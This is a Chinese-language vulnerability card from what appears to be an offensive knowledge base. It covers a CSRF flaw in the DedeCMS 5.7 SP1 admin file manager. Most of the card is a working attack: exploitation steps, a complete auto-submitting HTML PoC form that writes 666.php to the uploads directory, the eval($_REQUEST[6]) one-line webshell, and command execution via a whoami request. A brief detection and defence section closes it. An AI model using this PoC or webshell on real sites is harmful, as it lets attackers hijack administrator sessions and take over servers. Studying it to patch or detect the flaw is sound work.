---
id: web-generic-csrf-dedecms-file-manager-write-webshell
title: DedeCMS 5.7 SP1 后台文件式管理器无 CSRF Token：诱导已登录管理员访问恶意页，自动提交 fmdo=edit 在 uploads 目录写入 PHP WebShell
type: scenario
domain: web
path: web/generic/csrf
technique: dedecms-file-manager-csrf-webshell-write
tags:
- php
- dedecms
- cms
- csrf
- webshell
- file-write
- backend
cve: []
severity: high
confidence: high
affected_versions: DedeCMS v5.7 SP1
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:07:53+08:00'
  notes: 已对照原文与截图核对：img09 后台文件式管理器工作目录 /dedecms/uploads/uploads、文件名 666.php、内容 <?php eval($_REQUEST[6])?>；img10 Burp Generate CSRF PoC；img11 生成表单含 fmdo=edit/backurl/activepath=/dedecms/uploads/uploads/filename=666.php/str；img12 setTimeout 自动提交；img13 目录中 666.php 写入成功（0.02KB，2021-07-08 20:30:59）。affected_versions 按原文 v5.7 SP1 设置。判重：与 HadSky filesmanager CSRF 卡为不同产品/端点/参数（dedup likely_duplicate 仅模式相近），与 DedeCMS V6 直传卡前提不同，非同一条链；dup-scan 无本卡 pair。未复现。
url: /docs/web/generic/csrf/web-generic-csrf-dedecms-file-manager-write-webshell/
draft: false
kb_aliases:
- DedeCMS CSRF getshell
- 织梦 CSRF 写马
- file_manage_control.php CSRF
- fmdo=edit 写文件
- 后台文件式管理器 CSRF
- Burp Generate CSRF PoC
---

## 一句话结论

DedeCMS 5.7 SP1 后台「文件式管理器」的"修改/新建文件"提交到 `file_manage_control.php` 时没有 CSRF Token 等任何来源校验；攻击者构造一个自动提交的 HTML 表单（`fmdo=edit&backurl=&activepath=/uploads&filename=666.php&str=<?php eval($_REQUEST[6])?>`），诱导已登录的管理员访问，即可借管理员的会话把 PHP WebShell 写入 uploads 目录并访问执行。

## 原理

- **后台文件管理功能即写文件能力**：DedeCMS 后台「核心 → 文件式管理器」支持在指定工作目录新建/编辑文件，请求 `dede/file_manage_control.php` 的 `fmdo=edit` 分支会把 `filename` 与 `str`（文件内容）写入 `activepath` 指定目录（原文为 `/dedecms/uploads/uploads`），对文件类型/内容不做拦截，甚至直接允许 `.php`。
- **缺少 CSRF 防护**：表单提交没有 Token、Referer 校验或二次确认，仅依赖管理员的登录 Cookie；跨站表单可以直接携带 Cookie 提交（SameSite 未限制时），因此攻击者网页能代替管理员发起写文件请求。
- **利用形态**：用 Burp 的 "Generate CSRF PoC" 生成 HTML 表单，加上一小段 JS 在页面加载 100ms 后自动 `submit()`，把表单 POST 到目标的 `file_manage_control.php`；管理员在登录状态下打开该 HTML，浏览器自动带着后台会话完成写入。
- **为什么危害成立**：写入路径位于 Web 根下的 uploads 目录，`.php` 文件被 PHP 正常解析；文件内容为 `<?php eval($_REQUEST[6])?>` 一句话木马，访问 `http://target/uploads/666.php?6=<命令>` 即可执行命令。
- **前提是管理员已登录**：CSRF 不窃取凭据，只借用现有会话，因此攻击需要管理员在会话有效期内访问攻击者页面。

## 触发条件

- 目标为 DedeCMS v5.7 SP1（原文标注）；后台 `file_manage_control.php` 可访问。
- 管理员已登录后台且会话 Cookie 有效，访问攻击者可控页面/链接。
- 目标浏览器对跨站 POST 携带 Cookie 无 SameSite 限制（旧版浏览器/未设置 SameSite 的会话 Cookie）。
- uploads 目录可写且在 Web 根内。

## 利用步骤

1. 在后台「文件式管理器」正常提交一次"新建文件"（工作目录 `/dedecms/uploads/uploads`、文件名 `666.php`、内容 `<?php eval($_REQUEST[6])?>`），用 Burp 抓包。
2. 右键请求 → Engagement tools → Generate CSRF PoC，生成 HTML 表单。
3. 精简生成的 PoC：加入 `<script>function validate(){document.getElementById('a').submit();} setTimeout(validate,100)</script>`，并给 form 设置 `id="a"`，实现自动提交（原文做法）。
4. 把该 HTML 放在攻击者控制的站点，诱导已登录的管理员访问。
5. 管理员打开页面后，浏览器自动向 `file_manage_control.php` 提交写文件请求，`666.php` 落到 uploads 目录。
6. 访问 `http://target/uploads/666.php?6=whoami` 验证执行，再用管理工具连接/继续利用。

## PoC

```html
<html>
  <body>
    <script>
      function validate(){ document.getElementById('a').submit(); }
      setTimeout(validate, 100)
    </script>
    <form id="a" action="http://TARGET/dedecms/uploads/dede/file_manage_control.php" method="POST">
      <input type="hidden" name="fmdo" value="edit" />
      <input type="hidden" name="backurl" value="" />
      <input type="hidden" name="activepath" value="/dedecms/uploads/uploads" />
      <input type="hidden" name="filename" value="666.php" />
      <input type="hidden" name="str" value="&lt;?php eval($_REQUEST[6])?&gt;" />
      <input type="submit" value="Submit request" />
    </form>
  </body>
</html>
```

原文实测：管理员点击该 PoC 页面后，`666.php` 成功写入后台文件管理器目录并可访问。

## 变体与关联

- 同 CMS 的其他后台写文件入口（模板编辑、广告/配置项）若无 Token 同样可 CSRF 写马。
- 与库内 `web-generic-file-upload-dedecms-v6-file-manager-unfiltered-php` 的区别：该卡是 V6 直接上传无过滤（需已拿后台），本卡是 5.7 的 CSRF（借管理员会话），入口与前提不同。
- 通用变体：删除 CSRF 参数、GET/POST 切换、Token 未绑定会话等绕过（库内已有独立卡）。

## 检测与防御

- 检测：跨站来源（Referer 非本站）对 `file_manage_control.php` 的 POST；`fmdo=edit` 且 `str` 含 PHP 代码、`filename` 为 `.php` 的请求；后台目录突然出现新 PHP 文件。
- 防御：后台所有写操作加 CSRF Token 并校验 Referer/Origin；会话 Cookie 设 `SameSite=Lax/Strict`；后台文件管理器限制可写目录与文件类型（禁止 .php），或直接下线该功能；管理后台限制来源 IP/加二次认证。
